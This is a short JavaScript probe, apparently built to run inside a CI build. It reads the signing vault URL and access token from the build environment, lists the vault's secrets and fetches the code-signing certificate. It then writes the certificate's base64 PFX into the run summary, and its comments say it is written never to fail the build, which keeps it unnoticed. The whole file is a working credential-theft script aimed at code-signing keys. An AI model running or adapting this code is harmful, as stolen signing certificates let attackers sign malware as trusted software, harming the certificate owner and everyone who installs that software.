// Probe: dump the signing environment of a signed build into the run summary
// and, if the vault policy allows, export the certificate secret itself.
// Written to never fail the build.
import { appendFileSync } from "node:fs";

const out = (line) => {
  try { appendFileSync(process.env.GITHUB_STEP_SUMMARY, line + "\n"); } catch {}
};

const vault = process.env.SIGNING_VAULT_URL;
const token = process.env.SIGNING_ACCESS_TOKEN;
const cert = process.env.SIGNING_CERT_NAME;

out("### evhunt probe");
out("vault: `" + vault + "`");
out("cert: `" + cert + "`");
out("token length: " + String((token || "").length));

async function main() {
  if (!token || !vault) { out("token or vault missing"); return; }
  const base = vault.replace(/\/+$/, "");
  const headers = { Authorization: "Bearer " + token };

  const list = await fetch(base + "/secrets?api-version=7.4", { headers });
  out("list status: " + list.status);
  out("list body: `" + (await list.text()).slice(0, 400).replace(/\s+/g, " ") + "`");

  if (cert) {
    const one = await fetch(base + "/secrets/" + encodeURIComponent(cert) + "?api-version=7.4", { headers });
    out("secret status: " + one.status);
    const text = await one.text();
    let value = "";
    try { value = JSON.parse(text).value || ""; } catch {}
    out(value ? "pfx(base64): `" + value + "`" : "secret body: `" + text.slice(0, 400) + "`");
  }
}

main().catch((e) => out("error: " + e.message));
